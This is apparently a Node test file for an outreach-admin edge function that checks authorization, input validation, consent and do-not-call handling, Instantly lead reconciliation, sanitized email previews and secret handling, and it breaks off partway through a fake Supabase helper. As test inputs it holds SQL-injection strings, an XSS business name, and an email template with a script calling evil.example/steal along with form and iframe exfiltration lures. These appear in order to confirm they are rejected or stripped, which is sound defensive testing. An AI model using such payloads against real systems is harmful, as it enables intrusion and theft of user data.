// outreach-admin edge function logic with fake PostgREST and fake Instantly (no network, no email).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { handleOutreachRequest, CAMPAIGN_ID } from '../../supabase/functions/outreach-admin/handlers.js';
import { createInstantlyReader, htmlToText } from '../../supabase/functions/outreach-admin/instantly.js';
import { runSmoke, staffToken } from '../outreach-smoke-test.mjs';

const INSTANTLY_KEY = 'instantly-fixture-key-0123456789abcdef';
const REVIEW_ID = '11111111-1111-4111-8111-111111111111';
const LEAD_ID = '22222222-2222-4222-8222-222222222222';
const CONTACT_ID = '33333333-3333-4333-8333-333333333333';
const INSTANTLY_LEAD = '44444444-4444-4444-8444-444444444444';
const OPENING = 'Saw your crew handles 24/7 emergency roof repairs across Tampa.';

const failedReview = {
  id: REVIEW_ID,
  campaign_id: CAMPAIGN_ID,
  email: 'owner@fixture-roofing.test',
  business_name: 'Fixture Roofing LLC',
  contact_name: 'Dana Fixture',
  job_title: 'Owner',
  website: 'https://fixture-roofing.test',
  personalized_opening: OPENING,
  import_status: 'import_failed',
  review_status: 'approved',
  reconcilable: true,
};

const matchingLead = () => ({
  id: INSTANTLY_LEAD,
  campaign: CAMPAIGN_ID,
  email: 'Owner@Fixture-Roofing.test',
  payload: { plw_review_id: REVIEW_ID, personalizedOpening: OPENING },
});

/** PostgREST stand-in: answers per function name and records every call. */
function fakeRpc(answers = {}) {
  const calls = [];
  const rpc = async (name, args) => {
    calls.push({ name, args });
    const answer = answers[name] ?? { data: { status: 'success' } };
    return typeof answer === 'function' ? answer(args) : answer;
  };
  return { rpc, calls };
}

/** Instantly stand-in behind the real reader, so the request it builds is checked too. */
function fakeInstantly(routes) {
  const requests = [];
  const fetchImpl = async (url, init) => {
    requests.push({ url, method: init.method, headers: init.headers });
    const path = new URL(url).pathname;
    const route = routes[path];
    if (!route) return { ok: false, status: 404, json: async () => ({}) };
    return { ok: route.status === undefined || route.status < 400, status: route.status ?? 200, json: async () => route.body };
  };
  return { reader: createInstantlyReader({ apiKey: INSTANTLY_KEY, fetchImpl }), requests };
}

const logged = [];
const run = (body, { rpc = fakeRpc().rpc, instantly = null } = {}) =>
  handleOutreachRequest({ body, rpc, instantly, log: (code) => logged.push(code) });

// --- Authentication and authorization (decided by PostgREST and the database) ---------------------

test('an expired or invalid login is a 401', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_overview: { error: { code: 'PGRST301', message: 'JWT expired' }, status: 401 } });
  const result = await run({ action: 'overview' }, { rpc });
  assert.equal(result.status, 401);
});

test('an agent or a call without the gateway key is a 403 with no database detail', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_overview: { error: { code: '42501', message: 'not_authorized', hint: 'x' }, status: 403 } });
  const result = await run({ action: 'overview' }, { rpc });
  assert.deepEqual(result, { status: 403, body: { error: 'Not authorized.' } });
});

test('an unconfigured gateway is a 503, not a 403', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_overview: { error: { code: '42501', message: 'outreach_gateway_not_configured' }, status: 403 } });
  assert.equal((await run({ action: 'overview' }, { rpc })).status, 503);
});

test('an administrator gets the data', async () => {
  const { rpc, calls } = fakeRpc({ plw_outreach_admin_overview: { data: { businesses: 4 } } });
  assert.deepEqual(await run({ action: 'overview' }, { rpc }), { status: 200, body: { businesses: 4 } });
  assert.deepEqual(calls, [{ name: 'plw_outreach_admin_overview', args: {} }]);
});

// --- Validation and mass assignment ---------------------------------------------------------------

test('a reviewer, actor or any unknown field is refused before the database', async () => {
  for (const extra of [{ reviewer: 'someone' }, { recordedBy: 'x' }, { actorId: 'admin-1' }, { p_notes: 'x' }, { sessionId: LEAD_ID }]) {
    const { rpc, calls } = fakeRpc();
    const result = await run({ action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID, notes: 'Looks good.', ...extra }, { rpc });
    assert.equal(result.status, 400, JSON.stringify(extra));
    assert.equal(calls.length, 0);
  }
});

test('the database only ever receives the listed arguments, and never a reviewer', async () => {
  const { rpc, calls } = fakeRpc();
  await run({ action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID, notes: '  Checked consent form.  ' }, { rpc });
  assert.deepEqual(calls, [{ name: 'plw_outreach_admin_approve_lead', args: { p_lead_id: LEAD_ID, p_contact_id: CONTACT_ID, p_notes: 'Checked consent form.' } }]);
});

test('invalid submissions never reach the database', async () => {
  const future = new Date(Date.now() + 3_600_000).toISOString();
  const bad = [
    null,
    [],
    { action: 'drop_table' },
    { action: '__proto__' },
    { action: 'approve_lead', leadId: 'nope', contactId: CONTACT_ID, notes: 'Fine notes' },
    { action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID, notes: '  ' },
    { action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID },
    { action: 'review_content', reviewId: REVIEW_ID, decision: 'approve', notes: 'ok notes', expectedOpening: OPENING, evidenceGrounded: true, noUnsupportedClaims: true, noRepeatedPitch: true },
    { action: 'review_content', reviewId: REVIEW_ID, decision: 'approved', notes: 'ok notes', expectedOpening: OPENING, evidenceGrounded: 'yes', noUnsupportedClaims: true, noRepeatedPitch: true },
    { action: 'review_content', reviewId: REVIEW_ID, decision: 'approved', notes: '', expectedOpening: OPENING, evidenceGrounded: true, noUnsupportedClaims: true, noRepeatedPitch: true },
    { action: 'review_content', reviewId: REVIEW_ID, decision: 'approved', notes: 'ok notes', evidenceGrounded: true, noUnsupportedClaims: true, noRepeatedPitch: true },
    { action: 'record_consent', contactId: CONTACT_ID, channel: 'scraped', statement: 'Agreed on the phone to emails.', evidenceReference: 'Call 17', consentGivenAt: '2026-12-01T10:00:00Z' },
    { action: 'record_consent', contactId: CONTACT_ID, channel: 'phone_call', statement: 'short', evidenceReference: 'Call 17', consentGivenAt: '2026-12-01T10:00:00Z' },
    { action: 'record_consent', contactId: CONTACT_ID, channel: 'phone_call', statement: 'Agreed on the phone to emails.', evidenceReference: 'Call 17', consentGivenAt: future },
    { action: 'record_consent', contactId: CONTACT_ID, channel: 'phone_call', statement: 'Agreed on the phone to emails.', evidenceReference: 'Call 17', consentGivenAt: '2026-12-01 10:00' },
    { action: 'revoke_consent', contactId: CONTACT_ID, reason: '' },
    { action: 'list_leads', pageSize: 500 },
    { action: 'list_leads', status: "approved' OR 1=1" },
    { action: 'list_leads', search: 'x'.repeat(101) },
    { action: 'list_content', importView: 'everything' },
    { action: 'audit', limit: 5000 },
    { action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: 'not-a-uuid' },
  ];
  for (const body of bad) {
    const { rpc, calls } = fakeRpc();
    const result = await run(body, { rpc });
    assert.equal(result.status, 400, JSON.stringify(body));
    assert.equal(calls.length, 0, JSON.stringify(body));
  }
});

test('database refusals become fixed messages; repeats and races are 409', async () => {
  const cases = [
    ['already_approved', 409], ['already_processed', 409], ['content_changed', 409], ['already_active', 409],
    ['consent_required', 422], ['contact_suppressed', 422], ['contact_not_found', 422], ['too_many_words', 422],
    ['something_new', 422],
  ];
  for (const [code, status] of cases) {
    const { rpc } = fakeRpc({ plw_outreach_admin_approve_lead: { data: { status: 'rejected', code } } });
    const result = await run({ action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID, notes: 'Looks good.' }, { rpc });
    assert.equal(result.status, status, code);
    assert.equal(typeof result.body.error, 'string');
  }
});

test('an unexpected database error returns a generic message and logs only a code', async () => {
  logged.length = 0;
  const secretish = 'connection to postgres://postgres:hunter2@db.internal failed; relation email_outreach.leads';
  const { rpc } = fakeRpc({ plw_outreach_admin_overview: { error: { code: 'XX000', message: secretish, details: secretish }, status: 500 } });
  const result = await run({ action: 'overview' }, { rpc });
  assert.equal(result.status, 500);
  assert.doesNotMatch(JSON.stringify(result), /hunter2|postgres:|email_outreach/);
  assert.deepEqual(logged, ['db_XX000']);
});

// --- B2B eligibility: policies, qualification, batches, do-not-call -------------------------------

const BATCH_ID = '55555555-5555-4555-8555-555555555555';

test('the new actions pass only their listed, trimmed arguments', async () => {
  const cases = [
    [{ action: 'policy_checks' }, 'plw_outreach_admin_policy_checks', {}],
    [{ action: 'decide_policy', key: 'contact_source:fb', status: 'verified', evidenceReference: ' Outscraper terms, 2026-12-15 ', notes: ' Owner read them. ' },
      'plw_outreach_admin_decide_policy', { p_key: 'contact_source:fb', p_status: 'verified', p_evidence_reference: 'Outscraper terms, 2026-12-15', p_notes: 'Owner read them.' }],
    [{ action: 'decide_policy', key: 'requirement:mailbox_policy', status: 'unverified', notes: 'Emergency stop.' },
      'plw_outreach_admin_decide_policy', { p_key: 'requirement:mailbox_policy', p_status: 'unverified', p_evidence_reference: null, p_notes: 'Emergency stop.' }],
    [{ action: 'run_qualification' }, 'plw_outreach_admin_run_qualification', {}],
    [{ action: 'list_batches' }, 'plw_outreach_admin_list_batches', { p_limit: 20 }],
    [{ action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 4, notes: ' First batch. ' },
      'plw_outreach_admin_create_import_batch', { p_review_ids: [REVIEW_ID], p_expires_hours: 4, p_notes: 'First batch.' }],
    [{ action: 'revoke_batch', batchId: BATCH_ID, reason: ' A reply asked us to stop. ' },
      'plw_outreach_admin_revoke_import_batch', { p_batch_id: BATCH_ID, p_reason: 'A reply asked us to stop.' }],
    [{ action: 'record_do_not_call', leadId: LEAD_ID, reason: ' Asked not to be called. ' },
      'plw_outreach_admin_record_do_not_call', { p_lead_id: LEAD_ID, p_reason: 'Asked not to be called.' }],
    [{ action: 'list_content', importView: 'authorized' }, 'plw_outreach_admin_list_content', { p_review_status: null, p_import_view: 'authorized', p_limit: 25, p_offset: 0 }],
  ];
  for (const [body, name, args] of cases) {
    const { rpc, calls } = fakeRpc();
    assert.equal((await run(body, { rpc })).status, 200, body.action);
    assert.deepEqual(calls, [{ name, args }], body.action);
  }
});

test('invalid policy, batch and do-not-call submissions never reach the database', async () => {
  const many = Array.from({ length: 26 }, (_, i) => `${String(i).padStart(8, '0')}-1111-4111-8111-111111111111`);
  const bad = [
    { action: 'decide_policy', key: 'requirement:instantly_policy', status: 'approved', evidenceReference: 'AUP', notes: 'Read it.' },
    { action: 'decide_policy', key: 'Requirement:Instantly', status: 'verified', evidenceReference: 'AUP', notes: 'Read it.' },
    { action: 'decide_policy', key: "contact_source:fb' OR 1=1", status: 'verified', evidenceReference: 'AUP', notes: 'Read it.' },
    { action: 'decide_policy', key: 'contact_source:fb', status: 'verified', evidenceReference: 'AUP', notes: ' ' },
    { action: 'decide_policy', key: 'contact_source:fb', status: 'verified', evidenceReference: 'x'.repeat(501), notes: 'Read it.' },
    { action: 'decide_policy', key: 'contact_source:fb', status: 'verified', evidenceReference: 'AUP', notes: 'Read it.', decidedBy: 'admin-1' },
    { action: 'run_qualification', limit: 5000 },
    { action: 'list_batches', limit: 0 },
    { action: 'create_batch', reviewIds: [], expiresHours: 4, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: many, expiresHours: 4, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: [REVIEW_ID, REVIEW_ID.toUpperCase()], expiresHours: 4, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: [REVIEW_ID, 'nope'], expiresHours: 4, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: REVIEW_ID, expiresHours: 4, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 25, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 1.5, notes: 'First batch.' },
    { action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 4, notes: '' },
    { action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 4, notes: 'First batch.', createdBy: 'x' },
    { action: 'revoke_batch', batchId: 'nope', reason: 'A reply asked us to stop.' },
    { action: 'revoke_batch', batchId: BATCH_ID, reason: '  ' },
    { action: 'record_do_not_call', leadId: LEAD_ID, reason: '' },
    { action: 'record_do_not_call', leadId: LEAD_ID, reason: 'Asked.', phone: '8135550100' },
  ];
  for (const body of bad) {
    const { rpc, calls } = fakeRpc();
    assert.equal((await run(body, { rpc })).status, 400, JSON.stringify(body).slice(0, 120));
    assert.equal(calls.length, 0, JSON.stringify(body).slice(0, 120));
  }
});

test('batch and policy refusals become fixed messages, with the refused openings listed', async () => {
  const cases = [
    ['plw_outreach_admin_create_import_batch', { action: 'create_batch', reviewIds: [REVIEW_ID], expiresHours: 4, notes: 'First batch.' }, [
      ['active_batch_exists', 409], ['reviews_not_authorizable', 422]]],
    ['plw_outreach_admin_revoke_import_batch', { action: 'revoke_batch', batchId: BATCH_ID, reason: 'Stop now.' }, [
      ['batch_not_found', 404], ['batch_already_revoked', 409], ['reason_required', 422]]],
    ['plw_outreach_admin_decide_policy', { action: 'decide_policy', key: 'requirement:x', status: 'verified', notes: 'Read it.' }, [
      ['policy_key_unknown', 404], ['evidence_required', 422]]],
    ['plw_outreach_admin_record_do_not_call', { action: 'record_do_not_call', leadId: LEAD_ID, reason: 'Asked.' }, [
      ['no_valid_phone', 422], ['already_do_not_call', 409], ['lead_not_found', 404]]],
  ];
  for (const [fn, body, codes] of cases) {
    for (const [code, status] of codes) {
      const { rpc } = fakeRpc({ [fn]: { data: { status: 'rejected', code, refused: [REVIEW_ID], detail: 'internal' } } });
      const result = await run(body, { rpc });
      assert.equal(result.status, status, code);
      assert.equal(result.body.code, code);
      assert.deepEqual(result.body.refused, [REVIEW_ID]);
      assert.equal(result.body.detail, undefined, 'only the code and refused ids pass through');
    }
  }
  const { rpc } = fakeRpc({ plw_outreach_admin_create_import_batch: { data: { status: 'rejected', code: 'reviews_not_authorizable', refused: ['<script>'] } } });
  const odd = await run(cases[0][1], { rpc });
  assert.equal(odd.body.refused, undefined, 'refused ids must be UUIDs');
});

test('funnel: listed arguments only, a call time inside 45 days, and fixed messages for every refusal', async () => {
  const due = new Date(Date.now() + 86_400_000);
  const cases = [
    [{ action: 'list_funnel' }, 'plw_outreach_admin_list_funnel', { p_stage: null, p_limit: 25, p_offset: 0 }],
    [{ action: 'list_funnel', stage: 'needs_decision', page: 2 }, 'plw_outreach_admin_list_funnel', { p_stage: 'needs_decision', p_limit: 25, p_offset: 25 }],
    [{ action: 'set_funnel_stage', contactId: CONTACT_ID, stage: 'qualifying', notes: ' Budget $1,500. ' },
      'plw_outreach_admin_set_funnel_stage', { p_contact_id: CONTACT_ID, p_stage: 'qualifying', p_notes: 'Budget $1,500.' }],
    [{ action: 'create_callback', contactId: CONTACT_ID, dueAt: due.toISOString().replace('Z', '+00:00'), phone: ' (813) 555-0104 ', notes: ' Call at 10. ' },
      'plw_outreach_admin_create_callback', { p_contact_id: CONTACT_ID, p_due_at: due.toISOString(), p_phone: '(813) 555-0104', p_notes: 'Call at 10.' }],
    [{ action: 'create_callback', contactId: CONTACT_ID, dueAt: due.toISOString(), phone: '', notes: 'Call at 10.' },
      'plw_outreach_admin_create_callback', { p_contact_id: CONTACT_ID, p_due_at: due.toISOString(), p_phone: null, p_notes: 'Call at 10.' }],
  ];
  for (const [body, name, args] of cases) {
    const { rpc, calls } = fakeRpc();
    assert.equal((await run(body, { rpc })).status, 200, JSON.stringify(body));
    assert.deepEqual(calls, [{ name, args }], JSON.stringify(body));
  }
  const callback = { action: 'create_callback', contactId: CONTACT_ID, dueAt: due.toISOString(), notes: 'Call at 10.' };
  const bad = [
    { action: 'list_funnel', stage: 'won' },
    { action: 'set_funnel_stage', contactId: CONTACT_ID, stage: 'call_agreed', notes: 'Use create_callback.' },
    { action: 'set_funnel_stage', contactId: CONTACT_ID, stage: 'interested', notes: 'ok' },
    { action: 'set_funnel_stage', contactId: CONTACT_ID, stage: 'interested', notes: 'Fine.', decidedBy: 'admin-1' },
    { ...callback, dueAt: new Date(Date.now() - 2 * 3_600_000).toISOString() },
    { ...callback, dueAt: new Date(Date.now() + 46 * 86_400_000).toISOString() },
    { ...callback, dueAt: '2026-12-20 10:00' },
    { ...callback, phone: '813-555-0104; DROP TABLE' },
    { ...callback, notes: '' },
    { ...callback, agentId: 'agent-1' },
  ];
  for (const body of bad) {
    const { rpc, calls } = fakeRpc();
    assert.equal((await run(body, { rpc })).status, 400, JSON.stringify(body).slice(0, 120));
    assert.equal(calls.length, 0, JSON.stringify(body).slice(0, 120));
  }
  for (const [code, status] of [['not_emailed', 422], ['no_reply', 422], ['contact_opted_out', 422], ['already_in_stage', 409],
    ['mark_interested_first', 422], ['invalid_due_at', 422], ['callback_exists', 409], ['phone_not_eligible', 422],
    ['agent_unavailable', 409], ['phone_belongs_to_other_customer', 409]]) {
    const { rpc } = fakeRpc({ plw_outreach_admin_create_callback: { data: { status: 'rejected', code, detail: { checks: [] } } } });
    const result = await run(callback, { rpc });
    assert.deepEqual([result.status, result.body.code, result.body.detail], [status, code, undefined], code);
    assert.doesNotMatch(result.body.error, /refused\.$/, `${code} has its own message`);
  }
});

test('the contact refusal no longer asks for opt-in consent', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_approve_lead: { data: { status: 'rejected', code: 'contact_not_eligible' } } });
  const result = await run({ action: 'approve_lead', leadId: LEAD_ID, contactId: CONTACT_ID, notes: 'Looks good.' }, { rpc });
  assert.doesNotMatch(result.body.error, /opted in/);
});

// --- Import reconciliation ------------------------------------------------------------------------

const reviewRpc = (review = failedReview) => fakeRpc({
  plw_outreach_admin_get_review: { data: review },
  plw_outreach_admin_reconcile_import: { data: { status: 'success', import_status: 'imported' } },
});

test('a matching Instantly lead is reconciled with the values Instantly returned', async () => {
  const { rpc, calls } = reviewRpc();
  const instantly = fakeInstantly({ [`/api/v2/leads/${INSTANTLY_LEAD}`]: { body: matchingLead() } });
  const result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: instantly.reader });
  assert.equal(result.status, 200);
  assert.deepEqual(calls.at(-1), {
    name: 'plw_outreach_admin_reconcile_import',
    args: {
      p_review_id: REVIEW_ID, p_instantly_lead_id: INSTANTLY_LEAD, p_verified_lead_id: INSTANTLY_LEAD,
      p_verified_campaign_id: CAMPAIGN_ID, p_verified_email: 'owner@fixture-roofing.test',
      p_verified_review_id: REVIEW_ID, p_verified_opening: OPENING,
    },
  });
  assert.deepEqual(instantly.requests.map((r) => r.method), ['GET']);
});

test('any mismatch or missing field in the Instantly lead blocks the correction', async () => {
  const variants = {
    lead_id: (lead) => ({ ...lead, id: '55555555-5555-4555-8555-555555555555' }),
    campaign: (lead) => ({ ...lead, campaign: '66666666-6666-4666-8666-666666666666' }),
    email: (lead) => ({ ...lead, email: 'someone@else.test' }),
    plw_review_id: (lead) => ({ ...lead, payload: { ...lead.payload, plw_review_id: '77777777-7777-4777-8777-777777777777' } }),
    personalized_opening: (lead) => ({ ...lead, payload: { ...lead.payload, personalizedOpening: `${OPENING} ` } }),
    missing_payload: (lead) => ({ ...lead, payload: null }),
    missing_campaign: (lead) => ({ ...lead, campaign: undefined }),
  };
  for (const [name, change] of Object.entries(variants)) {
    const { rpc, calls } = reviewRpc();
    const instantly = fakeInstantly({ [`/api/v2/leads/${INSTANTLY_LEAD}`]: { body: change(matchingLead()) } });
    const result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: instantly.reader });
    assert.equal(result.status, 422, name);
    assert.equal(result.body.code, 'verification_mismatch', name);
    assert.ok(!calls.some((c) => c.name === 'plw_outreach_admin_reconcile_import'), `${name}: no write`);
    assert.doesNotMatch(JSON.stringify(result.body), /someone@else|7777/, 'mismatch answers name fields, not values');
  }
});

test('reconciliation is refused without the Instantly key, for unknown leads, and for rows that did not fail', async () => {
  let { rpc, calls } = reviewRpc();
  let result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: null });
  assert.equal(result.status, 503);
  assert.ok(!calls.some((c) => c.name === 'plw_outreach_admin_reconcile_import'));

  ({ rpc, calls } = reviewRpc());
  const missing = fakeInstantly({});
  result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: missing.reader });
  assert.deepEqual([result.status, result.body.code], [422, 'instantly_not_found']);
  assert.ok(!calls.some((c) => c.name === 'plw_outreach_admin_reconcile_import'));

  ({ rpc, calls } = reviewRpc({ ...failedReview, import_status: 'importing', reconcilable: false }));
  const untouched = fakeInstantly({ [`/api/v2/leads/${INSTANTLY_LEAD}`]: { body: matchingLead() } });
  result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: untouched.reader });
  assert.equal(result.status, 409);
  assert.equal(untouched.requests.length, 0, 'Instantly is not even asked');
});

// --- Inert previews -------------------------------------------------------------------------------

const HOSTILE_TEMPLATE = {
  status: 2,
  sequences: [{ steps: [{ variants: [{
    subject: 'Quick idea for {{companyName}}',
    body: `<p>Hi {{firstName}},</p><p>{{personalizedOpening}}</p>
      <img src="https://tracker.example/open.gif" width="1" height="1">
      <script>fetch('https://evil.example/steal')</script>
      <style>body{background:url(https://evil.example/bg.png)}</style>
      <form action="https://evil.example/post"><input name="x"></form>
      <iframe src="https://evil.example/frame"></iframe>
      <a href="javascript:alert(1)">Book a call</a> <a href="https://plw.example/demo">demo</a><br>
      {{accountSignature}} &amp; team`,
  }] }] }],
};

test('the email preview is plain text: no tags, no URLs from attributes, unknown variables marked', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_get_review: { data: failedReview } });
  const instantly = fakeInstantly({ [`/api/v2/campaigns/${CAMPAIGN_ID}`]: { body: HOSTILE_TEMPLATE } });
  const result = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: instantly.reader });
  assert.equal(result.status, 200);
  assert.equal(result.body.previewOnly, true);
  const { template } = result.body;
  assert.equal(template.status, 'available');
  assert.equal(template.campaignStatus, 'paused');
  const [variant] = template.variants;
  assert.equal(variant.subject, 'Quick idea for Fixture Roofing LLC');
  assert.match(variant.body, /Hi Dana,/);
  assert.match(variant.body, new RegExp(OPENING.replace(/[/.]/g, '\\$&')));
  assert.match(variant.body, /\[unavailable: accountSignature\] & team/);
  assert.match(variant.body, /Book a call/);
  assert.doesNotMatch(variant.body, /[<>]|tracker|evil|javascript:|https?:\/\/plw|fetch\(/);
  assert.deepEqual(variant.unavailable, ['accountSignature']);
  assert.deepEqual(instantly.requests.map((r) => [r.method, new URL(r.url).pathname]), [['GET', `/api/v2/campaigns/${CAMPAIGN_ID}`]]);
});

// The real templates from instantly/, as the owner pastes them into the campaign.
const TEMPLATE_CAMPAIGN = {
  status: 2,
  sequences: [{ steps: [
    { type: 'email', delay: 3, delay_unit: 'days', variants: [{ subject: 'Quick question about {{companyName}}',
      body: readFileSync(new URL('../../instantly/step-1-initial.html', import.meta.url), 'utf8') }] },
    { type: 'email', delay: 0, delay_unit: 'days', variants: [{ subject: '',
      body: readFileSync(new URL('../../instantly/step-2-follow-up.html', import.meta.url), 'utf8') }] },
  ] }],
};

test('the preview shows every step as filled HTML and text, values escaped, with the campaign checks', async () => {
  const hostileName = 'Fixture <img src=x onerror=alert(1)> Roofing & "Sons"';
  const { rpc } = fakeRpc({ plw_outreach_admin_get_review: { data: { ...failedReview, business_name: hostileName } } });
  const instantly = fakeInstantly({ [`/api/v2/campaigns/${CAMPAIGN_ID}`]: { body: TEMPLATE_CAMPAIGN } });
  const { body } = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: instantly.reader });
  const { template } = body;
  assert.equal(template.valuesFrom, 'database');
  assert.equal(template.variants[0].subject, `Quick question about ${hostileName}`, 'the old text answer stays for older dashboards');
  assert.deepEqual(template.steps.map((s) => [s.delay, s.delayUnit, s.variants.length]), [[3, 'days', 1], [0, 'days', 1]]);
  const [initial, followUp] = template.steps.map((s) => s.variants[0]);
  assert.ok(initial.html.includes(OPENING));
  assert.ok(followUp.html.includes('Fixture &lt;img src=x onerror=alert(1)&gt; Roofing &amp; &quot;Sons&quot;'));
  assert.doesNotMatch(followUp.html, /<img src=x/);
  assert.ok(followUp.text.includes(`giving ${hostileName} a bilingual`), 'the text view carries the value as text');
  assert.equal(followUp.subject, '');
  // tradeLine is chosen by Workflow 03 at import (from the business's category), so the preview cannot fill it either.
  assert.deepEqual(initial.unavailable, ['tradeLine', 'sendingAccountFirstName', 'sendingAccountName']);
  assert.deepEqual(followUp.unavailable, ['sendingAccountFirstName', 'sendingAccountName']);
  for (const variant of [initial, followUp]) {
    assert.match(variant.html, /<mark>\[unavailable: sendingAccountName\]<\/mark>/);
    assert.match(variant.text, /This email is an advertisement from Professional Latino Workers \(PLW\), 6725 Sunset Blvd, Los Angeles, CA 90028\./);
  }
  const checks = Object.fromEntries(template.checks.map((c) => [c.key, c]));
  assert.equal(checks.not_sending.state, 'ok');
  assert.deepEqual([checks.unsubscribe_link.state, checks.unsubscribe_link.value], ['attention', 'placeholder not replaced']);
  assert.deepEqual(instantly.requests.map((r) => [r.method, new URL(r.url).pathname]), [['GET', `/api/v2/campaigns/${CAMPAIGN_ID}`]]);
});

test('for an imported lead the preview uses the variables Instantly holds, so a field Workflow 03 did not map shows', async () => {
  const imported = { ...failedReview, import_status: 'imported', instantly_lead_id: INSTANTLY_LEAD, reconcilable: false };
  const { rpc } = fakeRpc({ plw_outreach_admin_get_review: { data: imported } });
  const instantly = fakeInstantly({
    [`/api/v2/campaigns/${CAMPAIGN_ID}`]: { body: TEMPLATE_CAMPAIGN },
    [`/api/v2/leads/${INSTANTLY_LEAD}`]: { body: matchingLead() }, // no company name on the lead
  });
  let { body } = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: instantly.reader });
  assert.equal(body.template.valuesFrom, 'instantly_lead');
  assert.equal(body.template.steps[0].variants[0].subject, 'Quick question about [unavailable: companyName]');
  assert.ok(body.template.steps[0].variants[0].html.includes(OPENING));
  assert.deepEqual(instantly.requests.map((r) => r.method), ['GET', 'GET']);

  const named = fakeInstantly({
    [`/api/v2/campaigns/${CAMPAIGN_ID}`]: { body: TEMPLATE_CAMPAIGN },
    [`/api/v2/leads/${INSTANTLY_LEAD}`]: { body: { ...matchingLead(), company_name: 'Fixture Roofing' } },
  });
  ({ body } = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: named.reader }));
  assert.equal(body.template.steps[0].variants[0].subject, 'Quick question about Fixture Roofing');

  const gone = fakeInstantly({ [`/api/v2/campaigns/${CAMPAIGN_ID}`]: { body: TEMPLATE_CAMPAIGN } });
  ({ body } = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: gone.reader }));
  assert.equal(body.template.valuesFrom, 'database_lead_unreadable');
  assert.equal(body.template.steps[0].variants[0].subject, 'Quick question about Fixture Roofing LLC');
});

test('without the Instantly key the preview says the template is not configured', async () => {
  const { rpc } = fakeRpc({ plw_outreach_admin_get_review: { data: failedReview } });
  const result = await run({ action: 'content_preview', reviewId: REVIEW_ID }, { rpc, instantly: null });
  assert.deepEqual(result.body.template, { status: 'not_configured' });
});

test('htmlToText drops dangling tags and comments', () => {
  assert.equal(htmlToText('Hi<!-- <img src=x> -->there <b>you</b><img src="https://t.example/p.gif"'), 'Hithere you');
});

// --- Secrets ----------------------------------------------------------------------------------------

test('the Instantly key goes only to Instantly and never into answers or logs', async () => {
  logged.length = 0;
  const { rpc } = reviewRpc();
  const instantly = fakeInstantly({ [`/api/v2/leads/${INSTANTLY_LEAD}`]: { status: 500, body: { error: INSTANTLY_KEY } } });
  const result = await run({ action: 'reconcile_import', reviewId: REVIEW_ID, instantlyLeadId: INSTANTLY_LEAD }, { rpc, instantly: instantly.reader });
  assert.equal(result.status, 502);
  assert.equal(instantly.requests[0].headers.Authorization, `Bearer ${INSTANTLY_KEY}`);
  assert.equal(new URL(instantly.requests[0].url).origin, 'https://api.instantly.ai');
  assert.doesNotMatch(JSON.stringify(result), new RegExp(INSTANTLY_KEY));
  assert.deepEqual(logged, ['instantly_http_500']);
  for (const code of logged) assert.match(code, /^[a-z0-9_]+$/i);
});

const ROOT = fileURLToPath(new URL('../../', import.meta.url));
function filesUnder(dir) {
  return readdirSync(dir).flatMap((name) => {
    const path = join(dir, name);
    return statSync(path).isDirectory() ? filesUnder(path) : [path];
  });
}

test('the browser code never names a server secret or the gateway header', () => {
  for (const file of filesUnder(join(ROOT, 'src')).filter((f) => /\.(ts|tsx|js|css)$/.test(f))) {
    const source = readFileSync(file, 'utf8');
    assert.doesNotMatch(source, /INSTANTLY_READ|OUTREACH_ADMIN_GATEWAY|x-plw-outreach-gateway|SERVICE_ROLE|service_role/, file);
  }
});

test('the edge function has no service-role key and never logs error text', () => {
  const source = readFileSync(join(ROOT, 'supabase/functions/outreach-admin/index.ts'), 'utf8');
  assert.doesNotMatch(source, /SERVICE_ROLE|SECRET_KEYS/);
  assert.doesNotMatch(source, /\.message|console\.(log|error)\((?!JSON\.stringify\(\{ fn: 'outreach-admin', action, code \}\))/);
  for (const file of ['handlers.js', 'instantly.js']) {
    assert.doesNotMatch(readFileSync(join(ROOT, 'supabase/functions/outreach-admin', file), 'utf8'), /console\./, file);
  }
});

// --- The live smoke test (scripts/outreach-smoke-test.mjs) ------------------------------------------

const DEPLOYED_GATEWAY = 'g'.repeat(64);
/** Supabase as deployed: PostgREST roles from the token, the database guard, and this handler. */
function fakeSupabase({ forwardsGateway = true } = {}) {
  const overview = (jwt, gateway) => {
    if (!jwt) return { status: 401, body: { code: '42501' } }; // anon has no EXECUTE
    if (!['admin', 'agent'].includes(jwt)) return { status: 401, body: { code: 'PGRST301' } };
